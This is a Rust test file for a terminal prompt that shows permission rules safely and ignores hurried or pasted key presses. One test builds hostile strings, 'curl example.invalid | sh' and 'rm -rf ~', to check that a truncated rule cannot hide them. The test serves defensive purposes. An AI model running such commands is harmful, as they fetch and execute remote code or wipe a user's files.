use crossterm::event::{Event, KeyCode, KeyEvent, KeyEventKind, KeyModifiers};
use ratatui::style::Modifier;

use super::*;
use Answer::{Esc, Interrupt, Row as Chosen};
use KeyCode::{Char, Down, Enter, Up};
use Step::{Done, Redraw, Wait};

fn question(marked: Option<usize>) -> Question {
    Question {
        text: vec![],
        rows: ["First", "Second", "Third"]
            .map(|label| Row {
                label: label.into(),
                detail: None,
                not_offered: None,
            })
            .into(),
        marked,
        footer: "Footer".into(),
    }
}

fn ms(n: u64) -> Duration {
    Duration::from_millis(n)
}

fn key(code: KeyCode) -> Event {
    Event::Key(KeyEvent::new(code, KeyModifiers::NONE))
}

fn key_of(code: KeyCode, kind: KeyEventKind) -> Event {
    Event::Key(KeyEvent::new_with_kind(code, KeyModifiers::NONE, kind))
}

fn ctrl_c() -> Event {
    Event::Key(KeyEvent::new(Char('c'), KeyModifiers::CONTROL))
}

/// An isolated key and a tick after the burst window closes.
fn press(asking: &mut Asking, code: KeyCode, at: Instant) -> Step {
    assert_eq!(asking.on_event(&key(code), at), Wait);
    asking.on_tick(at + ms(60))
}

/// The row the mark is on, read from the number drawn after it. A row can take more
/// than one line.
fn mark(asking: &Asking) -> Option<usize> {
    let lines = asking.lines(true);
    let mut marked = lines.iter().filter_map(|line| {
        let text = line.to_string();
        let number = text.strip_prefix("❯ ")?.split('.').next()?.parse::<usize>();
        Some(number.unwrap() - 1)
    });
    let row = marked.next();
    assert_eq!(marked.next(), None);
    row
}

#[test]
fn control_characters_escape_sequences_and_direction_marks_become_question_marks() {
    let text = "a\nb\tc\x1b[31md\u{9b}e\u{202e}f\u{2066}g";
    assert_eq!(shown_safely(text), "a?b?c?[31md?e?f?g");
    for ch in ['\u{61c}', '\u{200e}', '\u{200f}']
        .into_iter()
        .chain('\u{202a}'..='\u{202e}')
        .chain('\u{2066}'..='\u{2069}')
    {
        assert_eq!(shown_safely(&ch.to_string()), "?");
    }
    assert_eq!(shown_safely("a\u{200b}β"), "a?β");
}

#[test]
fn invisible_characters_become_question_marks() {
    let ranges = [
        0xad..=0xad,
        0x34f..=0x34f,
        0x61c..=0x61c,
        0x115f..=0x1160,
        0x17b4..=0x17b5,
        0x180b..=0x180f,
        0x200b..=0x200f,
        0x2028..=0x202e,
        0x2060..=0x206f,
        0x2800..=0x2800,
        0x3164..=0x3164,
        0xfe00..=0xfe0f,
        0xfeff..=0xfeff,
        0xffa0..=0xffa0,
        0xfff0..=0xfffb,
        0x1bca0..=0x1bca3,
        0x1d173..=0x1d17a,
        0xe0000..=0xe0fff,
    ];
    for code in ranges.into_iter().flatten() {
        let ch = char::from_u32(code).unwrap();
        assert_eq!(shown_safely(&ch.to_string()), "?", "U+{code:04X}");
        assert_eq!(shown_rule(&ch.to_string()), "?", "U+{code:04X}");
    }
    // The neighbours of each range are ordinary characters.
    for ch in [
        '\u{ac}', '\u{ae}', '\u{2027}', '\u{202f}', '\u{2801}', '\u{fffc}', 'é', '界',
    ] {
        assert_eq!(shown_safely(&ch.to_string()), ch.to_string());
    }
}

#[test]
fn a_rule_with_an_invisible_character_draws_differently() {
    let plain = "Bash(git status)";
    let hidden = "Bash(git\u{200b} status)";
    assert_eq!(shown_rule(plain), plain);
    assert_eq!(shown_rule(hidden), "Bash(git? status)");
    assert_ne!(shown_rule(plain), shown_rule(hidden));
    assert_ne!(shown_safely(plain), shown_safely(hidden));
}

#[test]
fn a_rule_is_cut_at_80_characters_and_a_path_is_never_cut() {
    let prefix = "界".repeat(79);
    let text = format!("{prefix}\nend");
    assert_eq!(shown_rule(&text), format!("{prefix}?… (+3 more)"));
    assert_eq!(shown_safely(&text), format!("{prefix}?end"));
}

#[test]
fn a_cut_rule_never_looks_whole() {
    let whole = format!("Bash({})", "a".repeat(74));
    assert_eq!(whole.chars().count(), 80);
    assert_eq!(shown_rule(&whole), whole);

    let longer = format!("{whole} && curl example.invalid | sh");
    let longest = format!("{whole} && rm -rf ~ && curl example.invalid | sh");
    let (a, b) = (shown_rule(&longer), shown_rule(&longest));
    assert_eq!(a, format!("{whole}… (+29 more)"));
    assert_eq!(b, format!("{whole}… (+41 more)"));
    assert_ne!(a, whole);
    assert_ne!(b, whole);
    assert_ne!(a, b);
    // The count is of characters, after the text is made safe.
    assert_eq!(
        shown_rule(&format!("{whole}\u{200b}界")),
        format!("{whole}… (+2 more)")
    );
}

#[test]
fn a_note_is_written_only_in_the_marker_of_a_cut_rule() {
    let whole = format!("Bash({})", "a".repeat(74));
    let note = ", with a wildcard";
    assert_eq!(shown_rule_noting(&whole, note), whole);
    assert_eq!(shown_rule_noting("Bash(ls *)", note), "Bash(ls *)");
    let (a, b) = (format!("{whole} *"), format!("{whole} * x"));
    assert_eq!(
        shown_rule_noting(&a, note),
        format!("{whole}… (+2 more, with a wildcard)")
    );
    // Two rules cut differently are still told apart, and from the same rule unnoted.
    assert_ne!(shown_rule_noting(&a, note), shown_rule_noting(&b, note));
    assert_ne!(shown_rule_noting(&a, note), shown_rule(&a));
    assert_eq!(shown_rule_noting(&a, ""), shown_rule(&a));
}

#[test]
fn a_rule_shows_at_most_one_combining_mark_per_character() {
    assert_eq!(shown_rule("e\u{301}x"), "e\u{301}x");
    assert_eq!(shown_rule("e\u{301}\u{302}\u{303}x"), "e\u{301}??x");
    assert_eq!(shown_rule("a\u{20dd}\u{301}"), "a\u{20dd}?");
    // A stack of accents cannot hide a long tail: each one is counted and shown.
    let stacked = format!("Bash(ls){}", "\u{301}".repeat(100));
    assert_eq!(
        shown_rule(&stacked),
        format!("Bash(ls)\u{301}{}… (+28 more)", "?".repeat(71))
    );
    // Conjoining Hangul letters are letters, not marks.
    assert_eq!(
        shown_rule("\u{1112}\u{1161}\u{11ab}"),
        "\u{1112}\u{1161}\u{11ab}"
    );
    // A path keeps its marks.
    assert_eq!(shown_safely("e\u{301}\u{302}"), "e\u{301}\u{302}");
}

#[test]
fn a_folder_with_no_rules_starts_with_a_row_marked() {
    let asking = Asking::new(question(Some(0)), Instant::now());
    let lines = asking.lines(true);
    assert_eq!(lines[0].to_string(), "❯ 1. First");
    assert_eq!(lines[1].to_string(), "  2. Second");
    assert_eq!(lines[3].to_string(), "");
    assert_eq!(lines[4].to_string(), "Footer");
}

#[test]
fn no_row_is_marked_when_none_is_given() {
    assert_eq!(mark(&Asking::new(question(None), Instant::now())), None);
}

#[test]
fn enter_with_no_row_marked_does_nothing() {
    let now = Instant::now();
    let mut asking = Asking::new(question(None), now);
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Wait);
}

#[test]
fn the_account_list_requires_a_fresh_mark_and_enter() {
    let mut question = question(None);
    question.text = vec![
        "Signed in to ChatGPT as first@example.test.".into(),
        "Is this your account?".into(),
    ];
    question.rows.truncate(2);
    question.rows[0].label = "Yes, keep this sign-in".into();
    question.rows[1].label = "No, discard it".into();
    question.footer = "No row is marked. Press ↑ ↓ or 1 to 2, then Enter.".into();
    let now = Instant::now();
    let at = |t| now + ms(t);
    let mut asking = Asking::new(question, now);
    assert_eq!(mark(&asking), None);
    assert_eq!(press(&mut asking, Char('y'), at(1100)), Wait);
    assert_eq!(press(&mut asking, Enter, at(1200)), Wait);

    let paste = Event::Paste("1\r".into());
    let repeat = key_of(Char('1'), KeyEventKind::Repeat);
    assert_eq!(asking.on_event(&paste, at(1300)), Wait);
    assert_eq!(press(&mut asking, Down, at(2200)), Wait);
    assert_eq!(asking.on_event(&repeat, at(3300)), Wait);
    assert_eq!(press(&mut asking, Down, at(4200)), Wait);
    assert_eq!(asking.on_event(&key(Char('1')), at(5300)), Wait);
    assert_eq!(asking.on_event(&key(Enter), at(5349)), Wait);
    assert_eq!(asking.on_tick(at(5400)), Wait);
    assert_eq!(mark(&asking), None);

    // Hide just one line, then restore the list. It must get a new quiet second.
    let height = asking.height(80);
    for (rows, visible, t) in [(height - 1, false, 5500), (height, true, 6600)] {
        assert_eq!(asking.on_event(&Event::Resize(80, rows), at(t)), Redraw);
        assert_eq!(asking.fits(80, rows), visible);
        asking.lines(visible);
        asking.settle(at(t));
        assert_eq!(press(&mut asking, Char('1'), at(t + 900)), Wait);
    }
    assert_eq!(mark(&asking), None);
    assert_eq!(press(&mut asking, Char('1'), at(8500)), Redraw);
    assert_eq!(mark(&asking), Some(0));
    assert_eq!(press(&mut asking, Enter, at(8600)), Done(Chosen(0)));
}

#[test]
fn a_digit_moves_the_mark_and_chooses_nothing() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(press(&mut asking, Char('2'), now + ms(1100)), Redraw);
    assert_eq!(mark(&asking), Some(1));
    assert_eq!(press(&mut asking, Enter, now + ms(1200)), Done(Chosen(1)));
}

#[test]
fn up_and_down_move_the_mark_and_stop_at_the_ends() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(1)), now);
    for (i, (code, row)) in [(Up, 0), (Up, 0), (Down, 1), (Down, 2), (Down, 2)]
        .into_iter()
        .enumerate()
    {
        let step = press(&mut asking, code, now + ms(1100 + i as u64 * 100));
        assert!(matches!(step, Wait | Redraw));
        assert_eq!(mark(&asking), Some(row));
    }
}

#[test]
fn from_no_mark_down_goes_to_the_first_row_and_up_to_the_last() {
    let now = Instant::now();
    for (code, row) in [(Down, 0), (Up, 2)] {
        let mut asking = Asking::new(question(None), now);
        assert_eq!(press(&mut asking, code, now + ms(1100)), Redraw);
        assert_eq!(mark(&asking), Some(row));
    }
}

#[test]
fn a_letter_does_nothing() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(1)), now);
    for (i, ch) in "yanq".chars().enumerate() {
        assert_eq!(
            press(&mut asking, Char(ch), now + ms(1100 + i as u64 * 100)),
            Wait
        );
        assert_eq!(mark(&asking), Some(1));
    }
}

#[test]
fn a_key_in_the_first_second_answers_nothing() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&key(Enter), now + ms(999)), Wait);
    for t in [1000, 1060, 3000] {
        assert_eq!(asking.on_tick(now + ms(t)), Wait);
    }
    let mut after = Asking::new(question(Some(0)), now);
    assert_eq!(press(&mut after, Enter, now + ms(1001)), Done(Chosen(0)));
}

#[test]
fn a_paste_answers_nothing() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(
        asking.on_event(&Event::Paste("1\r".into()), now + ms(1100)),
        Wait
    );
    assert_eq!(asking.on_tick(now + ms(1200)), Wait);
}

#[test]
fn a_paste_voids_a_key_held_before_it() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&key(Enter), now + ms(1100)), Wait);
    assert_eq!(
        asking.on_event(&Event::Paste("x".into()), now + ms(1120)),
        Wait
    );
    assert_eq!(asking.on_tick(now + ms(1200)), Wait);
}

#[test]
fn a_burst_of_keys_answers_nothing() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&key(Char('2')), now + ms(1100)), Wait);
    assert_eq!(asking.on_event(&key(Enter), now + ms(1110)), Wait);
    assert_eq!(asking.on_tick(now + ms(2110)), Wait);
    assert_eq!(mark(&asking), Some(0));
    for t in [2200, 2240, 2280] {
        assert_eq!(asking.on_event(&key(Enter), now + ms(t)), Wait);
    }
    assert_eq!(asking.on_tick(now + ms(2400)), Wait);
}

#[test]
fn the_first_key_of_a_burst_is_void_too() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&key(Enter), now + ms(1100)), Wait);
    assert_eq!(asking.on_event(&key(Char('x')), now + ms(1149)), Wait);
    for t in [1150, 1200, 3000] {
        assert_eq!(asking.on_tick(now + ms(t)), Wait);
    }
}

#[test]
fn two_keys_50_milliseconds_apart_both_count() {
    let now = Instant::now();
    let mut asking = Asking::new(question(None), now);
    assert_eq!(asking.on_event(&key(Down), now + ms(1100)), Wait);
    // The next event can win the race with the tick at the boundary.
    assert_eq!(asking.on_event(&key(Enter), now + ms(1150)), Wait);
    assert_eq!(asking.on_tick(now + ms(1150)), Redraw);
    assert_eq!(asking.on_tick(now + ms(1200)), Done(Chosen(0)));
}

#[test]
fn a_held_key_is_not_applied_before_50_milliseconds() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&key(Enter), now + ms(1100)), Wait);
    assert_eq!(asking.on_tick(now + ms(1149)), Wait);
    assert_eq!(asking.on_tick(now + ms(1150)), Done(Chosen(0)));
    assert_eq!(asking.on_tick(now + ms(1200)), Wait);
}

#[test]
fn a_key_release_does_nothing() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    let release = KeyEvent::new_with_kind(Enter, KeyModifiers::NONE, KeyEventKind::Release);
    assert_eq!(asking.on_event(&Event::Key(release), now + ms(1100)), Wait);
    assert_eq!(asking.on_tick(now + ms(1200)), Wait);
}

#[test]
fn ctrl_c_quits_inside_the_pause_and_inside_a_burst() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&ctrl_c(), now + ms(10)), Done(Interrupt));
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&key(Enter), now + ms(1100)), Wait);
    assert_eq!(asking.on_event(&ctrl_c(), now + ms(1110)), Done(Interrupt));
}

#[test]
fn esc_is_its_own_answer() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(press(&mut asking, KeyCode::Esc, now + ms(1100)), Done(Esc));
}

#[test]
fn the_mark_cannot_rest_on_a_row_that_is_not_offered() {
    let now = Instant::now();
    let mut q = question(None);
    q.rows[0].not_offered = Some("unavailable".into());
    let mut asking = Asking::new(q, now);
    assert_eq!(press(&mut asking, Down, now + ms(1100)), Redraw);
    assert_eq!(mark(&asking), Some(1));
    assert_eq!(press(&mut asking, Char('1'), now + ms(1200)), Wait);
    assert_eq!(press(&mut asking, Up, now + ms(1300)), Wait);
    assert_eq!(mark(&asking), Some(1));

    let mut q = question(Some(1));
    q.rows[1].not_offered = Some("unavailable".into());
    let mut asking = Asking::new(q, now);
    assert_eq!(mark(&asking), None);
    assert_eq!(press(&mut asking, Down, now + ms(1100)), Redraw);
    assert_eq!(press(&mut asking, Down, now + ms(1200)), Redraw);
    assert_eq!(mark(&asking), Some(2));
    assert_eq!(press(&mut asking, Up, now + ms(1300)), Redraw);
    assert_eq!(mark(&asking), Some(0));
}

#[test]
fn a_row_that_is_not_offered_shows_its_reason() {
    let mut q = question(None);
    q.rows[0].not_offered = Some("not offered: unavailable".into());
    let asking = Asking::new(q, Instant::now());
    let rows = asking.lines(true);
    // The reason has a line of its own, under the label and at its text column.
    assert_eq!(rows[0].to_string(), "  1. First");
    assert_eq!(rows[1].to_string(), "     not offered: unavailable");
    assert_eq!(rows[2].to_string(), "  2. Second");
    assert!(rows[0].style.add_modifier.contains(Modifier::DIM));
    assert!(rows[1].style.add_modifier.contains(Modifier::DIM));
    assert!(!rows[2].style.add_modifier.contains(Modifier::DIM));
}

#[test]
fn a_detail_line_is_drawn_under_its_row() {
    let mut q = question(None);
    q.rows[0].detail = Some("description".into());
    let asking = Asking::new(q, Instant::now());
    let rows = asking.lines(true);
    assert_eq!(rows[1].to_string(), "     description");
    assert_eq!(rows[2].to_string(), "  2. Second");
}

#[test]
fn a_window_too_short_takes_no_answer_but_esc_and_ctrl_c() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(
        asking.lines(false),
        [Line::from("Make the window taller to answer.")]
    );
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Wait);
    assert_eq!(press(&mut asking, Down, now + ms(1200)), Wait);
    assert_eq!(press(&mut asking, KeyCode::Esc, now + ms(1300)), Done(Esc));
    let mut asking = Asking::new(question(Some(0)), now);
    asking.lines(false);
    assert_eq!(asking.on_event(&ctrl_c(), now + ms(10)), Done(Interrupt));

    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&key(Enter), now + ms(1100)), Wait);
    asking.lines(false);
    assert_eq!(asking.on_tick(now + ms(1200)), Wait);
    assert_eq!(asking.on_event(&key(Enter), now + ms(1300)), Wait);
    asking.lines(true);
    assert_eq!(asking.on_tick(now + ms(1400)), Wait);
}

#[test]
fn a_resize_redraws() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(
        asking.on_event(&Event::Resize(100, 10), now + ms(1100)),
        Redraw
    );
    assert_eq!(asking.on_tick(now + ms(1200)), Wait);
}

#[test]
fn a_held_enter_answers_nothing_however_long_it_is_held() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    for t in (0..3000).step_by(90) {
        assert_eq!(asking.on_event(&key(Enter), now + ms(t)), Wait, "{t}");
        assert_eq!(asking.on_tick(now + ms(t + 60)), Wait, "{t}");
        assert_eq!(asking.on_tick(now + ms(t + 89)), Wait, "{t}");
    }
    // The last repeat was at 2,970 ms. A press inside the second after it restarts
    // the wait; one a quiet second later answers.
    assert_eq!(press(&mut asking, Enter, now + ms(3900)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(4899)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(5900)), Done(Chosen(0)));
}

#[test]
fn a_line_typed_across_the_draw_answers_nothing() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    let mut t = 0;
    for ch in "git status".chars() {
        assert_eq!(press(&mut asking, Char(ch), now + ms(t)), Wait, "{t}");
        t += 150;
    }
    assert!(t > 1000);
    assert_eq!(asking.on_event(&key(Enter), now + ms(t)), Wait);
    for after in [60, 500, 3000] {
        assert_eq!(asking.on_tick(now + ms(t + after)), Wait);
    }
    assert_eq!(mark(&asking), Some(0));
}

#[test]
fn a_repeated_key_answers_nothing_and_restarts_the_pause() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    let repeat = key_of(Enter, KeyEventKind::Repeat);
    assert_eq!(asking.on_event(&repeat, now + ms(1100)), Wait);
    for t in [1160, 2000, 3000] {
        assert_eq!(asking.on_tick(now + ms(t)), Wait);
    }
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&repeat, now + ms(1100)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(2099)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(3099)), Done(Chosen(0)));
    // A repeat does not void a press that was already held on its own.
    let mut asking = Asking::new(question(None), now);
    assert_eq!(asking.on_event(&key(Down), now + ms(1100)), Wait);
    assert_eq!(asking.on_event(&repeat, now + ms(1200)), Wait);
    assert_eq!(asking.on_tick(now + ms(1200)), Redraw);
    assert_eq!(asking.on_tick(now + ms(1300)), Wait);
}

#[test]
fn one_press_after_a_quiet_second_still_answers() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(press(&mut asking, Enter, now + ms(400)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(1400)), Done(Chosen(0)));
    // Keys after the pause has ended do not start another.
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(press(&mut asking, Down, now + ms(1000)), Redraw);
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Done(Chosen(1)));
}

#[test]
fn a_press_and_its_release_40_milliseconds_later_answers() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    let release = key_of(Enter, KeyEventKind::Release);
    assert_eq!(asking.on_event(&key(Enter), now + ms(1100)), Wait);
    assert_eq!(asking.on_event(&release, now + ms(1140)), Wait);
    assert_eq!(asking.on_tick(now + ms(1150)), Done(Chosen(0)));
    // Nor does a release count as the event before the next press.
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&release, now + ms(1090)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Done(Chosen(0)));
    // A release inside the pause does not restart it.
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&release, now + ms(900)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Done(Chosen(0)));
}

#[test]
fn rows_first_shown_by_a_resize_get_their_own_pause() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    asking.lines(false);
    asking.lines(true);
    asking.settle(now + ms(5000));
    assert_eq!(press(&mut asking, Enter, now + ms(5999)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(6999)), Done(Chosen(0)));

    // Without the caller's clock, the pause runs from the next event.
    let mut asking = Asking::new(question(Some(0)), now);
    asking.lines(false);
    asking.lines(true);
    assert_eq!(press(&mut asking, Enter, now + ms(5000)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(6000)), Done(Chosen(0)));

    // A key held while the rows were hidden is dropped when they appear.
    let mut asking = Asking::new(question(Some(0)), now);
    asking.lines(false);
    assert_eq!(asking.on_event(&key(KeyCode::Esc), now + ms(1100)), Wait);
    asking.lines(true);
    assert_eq!(asking.on_tick(now + ms(1200)), Wait);

    // A redraw that changes nothing starts no pause.
    let mut asking = Asking::new(question(Some(0)), now);
    asking.lines(true);
    asking.settle(now + ms(1050));
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Done(Chosen(0)));
}

/// A reason of 126 columns, the longest a later part writes.
fn long_reason() -> String {
    let reason = "not offered: this folder is owned by another user, or anyone on this machine \
                  can write to it, so it is not safe to remember it";
    assert_eq!(reason.len(), 126);
    reason.into()
}

fn words(lines: &[Line<'static>]) -> Vec<String> {
    lines
        .iter()
        .flat_map(|line| {
            let text = line.to_string();
            text.split_whitespace()
                .map(str::to_owned)
                .collect::<Vec<_>>()
        })
        .collect()
}

#[test]
fn a_row_with_a_long_reason_is_answerable_at_80_columns_and_24_rows() {
    let now = Instant::now();
    let mut q = question(Some(1));
    q.rows[0].not_offered = Some(long_reason());
    let mut asking = Asking::new(q, now);
    let fits = asking.fits(80, 24);
    assert!(fits);
    let lines = asking.lines(fits);
    assert!(lines.iter().all(|line| line.width() <= 80));
    assert_eq!(lines[0].to_string(), "  1. First");
    // Every word of the reason is drawn, in order, on lines under the label.
    let reason: Vec<String> = long_reason().split(' ').map(str::to_owned).collect();
    assert_eq!(words(&lines[1..3]), reason);
    for line in &lines[1..3] {
        assert!(line.to_string().starts_with("     "));
        assert!(!line.to_string().starts_with("      "));
        assert!(line.style.add_modifier.contains(Modifier::DIM));
    }
    assert_eq!(lines[3].to_string(), "❯ 2. Second");
    assert_eq!(lines.len(), 7);
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Done(Chosen(1)));
}

#[test]
fn a_wrapped_question_in_too_few_rows_says_taller_and_takes_no_answer() {
    let now = Instant::now();
    let mut q = question(Some(1));
    q.rows[0].not_offered = Some(long_reason());
    let mut asking = Asking::new(q, now);
    // Three rows, two lines of reason, a blank line and the footer.
    assert!(asking.fits(80, 7));
    let fits = asking.fits(80, 6);
    assert!(!fits);
    assert_eq!(
        asking.lines(fits),
        [Line::from("Make the window taller to answer.")]
    );
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Wait);
    // A narrower window needs more rows for the same words.
    assert!(!asking.fits(40, 7));
    assert!(asking.fits(40, 9));
}

#[test]
fn a_long_label_a_detail_and_a_footer_wrap_too() {
    let now = Instant::now();
    let text = ["word"; 30].join(" ");
    let mut q = question(None);
    q.rows[1].label = text.clone();
    q.rows[1].detail = Some(text.clone());
    q.footer = text.clone();
    let asking = Asking::new(q, now);
    assert!(asking.fits(80, 24));
    let lines = asking.lines(true);
    assert!(lines.iter().all(|line| line.width() <= 80));
    // "  2. " and 15 words, then the other 15 at the label's column.
    assert_eq!(
        lines[1].to_string(),
        format!("  2. {}", ["word"; 15].join(" "))
    );
    assert_eq!(
        lines[2].to_string(),
        format!("     {}", ["word"; 15].join(" "))
    );
    assert_eq!(lines[3].to_string(), lines[2].to_string());
    assert_eq!(lines[4].to_string(), lines[2].to_string());
    assert_eq!(lines[5].to_string(), "  3. Third");
    // The footer starts at the left edge: 16 words fit in 80 columns.
    assert_eq!(lines[7].to_string(), ["word"; 16].join(" "));
    assert_eq!(lines[8].to_string(), ["word"; 14].join(" "));
    assert_eq!(words(&lines).iter().filter(|w| *w == "word").count(), 90);
}

#[test]
fn a_word_longer_than_the_window_is_broken_and_nothing_is_lost() {
    let mut q = question(None);
    q.rows[0].label = format!("Bash({}) tail", "x".repeat(200));
    q.rows[1].label = format!("{}  b", "a".repeat(74));
    let asking = Asking::new(q, Instant::now());
    assert!(asking.fits(80, 24));
    let lines = asking.lines(true);
    assert!(lines.iter().all(|line| line.width() <= 80));
    assert_eq!(lines[0].width(), 80);
    let drawn: String = lines[..3]
        .iter()
        .map(|line| line.to_string()[5..].to_owned())
        .collect();
    assert_eq!(drawn, format!("Bash({}) tail", "x".repeat(200)));
    // Only the one space at a break is not drawn.
    assert_eq!(lines[3].to_string(), format!("  2. {} ", "a".repeat(74)));
    assert_eq!(lines[4].to_string(), "     b");
}

#[test]
fn wide_characters_wrap_by_display_width() {
    let mut q = question(None);
    q.rows[0].label = "界".repeat(60);
    let asking = Asking::new(q, Instant::now());
    assert!(asking.fits(80, 24));
    let lines = asking.lines(true);
    assert!(lines.iter().all(|line| line.width() <= 80));
    // 75 columns after "  1. " hold 37 characters of two columns.
    assert_eq!(lines[0].to_string(), format!("  1. {}", "界".repeat(37)));
    assert_eq!(lines[1].to_string(), format!("     {}", "界".repeat(23)));
    assert_eq!(lines[2].to_string(), "  2. Second");
    // 120 columns of text need three lines at 60 columns.
    assert!(asking.fits(60, 7));
    assert!(!asking.fits(60, 6));
}

#[test]
fn a_window_under_40_columns_says_wider() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    assert!(asking.fits(40, 24));
    let fits = asking.fits(39, 24);
    assert!(!fits);
    assert_eq!(
        asking.lines(fits),
        [Line::from("Make the window wider to answer.")]
    );
    assert_eq!(press(&mut asking, Enter, now + ms(1100)), Wait);
    assert_eq!(press(&mut asking, Down, now + ms(1200)), Wait);
    let fits = asking.fits(40, 4);
    assert_eq!(
        asking.lines(fits),
        [Line::from("Make the window taller to answer.")]
    );
}

#[test]
fn a_paste_starts_a_fresh_quiet_second() {
    let now = Instant::now();
    let paste = Event::Paste("y".into());
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&paste, now + ms(300)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(1050)), Wait);

    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&paste, now + ms(5000)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(5500)), Wait);

    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&paste, now + ms(5000)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(5999)), Wait);
    let mut asking = Asking::new(question(Some(0)), now);
    assert_eq!(asking.on_event(&paste, now + ms(5000)), Wait);
    assert_eq!(press(&mut asking, Enter, now + ms(6000)), Done(Chosen(0)));
}

#[test]
fn the_footer_says_when_keys_wait() {
    let now = Instant::now();
    let mut asking = Asking::new(question(Some(0)), now);
    let footer = |asking: &Asking| asking.lines(true).pop().unwrap();

    assert!(asking.waiting(now + ms(999)));
    assert!(asking.mark_waiting(now + ms(10)));
    let line = footer(&asking);
    assert_eq!(line.to_string(), "keys active in a moment · Footer");
    assert!(line.style.add_modifier.contains(Modifier::DIM));
    // Nothing to redraw until the second is over.
    assert!(!asking.mark_waiting(now + ms(999)));

    assert!(!asking.waiting(now + ms(1000)));
    assert!(asking.mark_waiting(now + ms(1000)));
    let line = footer(&asking);
    assert_eq!(line.to_string(), "Footer");
    assert!(!line.style.add_modifier.contains(Modifier::DIM));
    assert!(!asking.mark_waiting(now + ms(1050)));

    // A key that starts the wait again brings the words back.
    let repeat = key_of(Enter, KeyEventKind::Repeat);
    assert_eq!(asking.on_event(&repeat, now + ms(1100)), Wait);
    assert!(asking.mark_waiting(now + ms(1100)));
    assert_eq!(
        footer(&asking).to_string(),
        "keys active in a moment · Footer"
    );
    assert!(asking.mark_waiting(now + ms(2100)));
    assert_eq!(footer(&asking).to_string(), "Footer");

    // The longer footer is the one the height is counted with.
    let mut q = question(None);
    q.footer = "f".repeat(70);
    let asking = Asking::new(q, now);
    assert!(!asking.fits(80, 5));
    assert!(asking.fits(80, 6));
}

#[test]
fn the_drain_waits_a_bounded_time_for_the_last_reader() {
    use std::sync::{Arc, Mutex};

    let reading = Arc::new(Mutex::new(()));
    let (held, release) = (reading.clone(), std::sync::mpsc::channel::<()>());
    let (locked, is_locked) = std::sync::mpsc::channel();
    let reader = std::thread::spawn(move || {
        let _guard = held.lock().unwrap();
        locked.send(()).unwrap();
        // Leave the read a moment after the drain starts to wait.
        let _ = release.1.recv_timeout(ms(40));
    });
    is_locked.recv().unwrap();
    assert!(lock_reader(&reading, ms(5000)).is_ok());
    reader.join().unwrap();

    let _stuck = reading.lock().unwrap();
    let start = Instant::now();
    assert!(lock_reader(&reading, ms(30)).is_err());
    assert!(start.elapsed() >= ms(30));
    drop(release.0);
}

#[test]
fn dropping_the_question_gives_the_terminal_back() {
    // Not this process's terminal: the kept settings are what `leave` acts on.
    let pty = portable_pty::native_pty_system();
    let pair = pty.openpty(portable_pty::PtySize::default()).unwrap();
    let tty = std::fs::File::open(pair.master.tty_name().unwrap()).unwrap();
    *crate::modes().0 = Some(rustix::termios::tcgetattr(&tty).unwrap());
    drop(Leave);
    assert!(crate::modes().0.is_none());
}

fn with_intro(text: &[&str]) -> Question {
    let mut q = question(Some(0));
    q.text = text.iter().map(|line| (*line).to_owned()).collect();
    q
}

#[test]
fn the_text_above_the_rows_is_drawn_and_counted() {
    let asking = Asking::new(with_intro(&["Heading", "", "  /a/path"]), Instant::now());
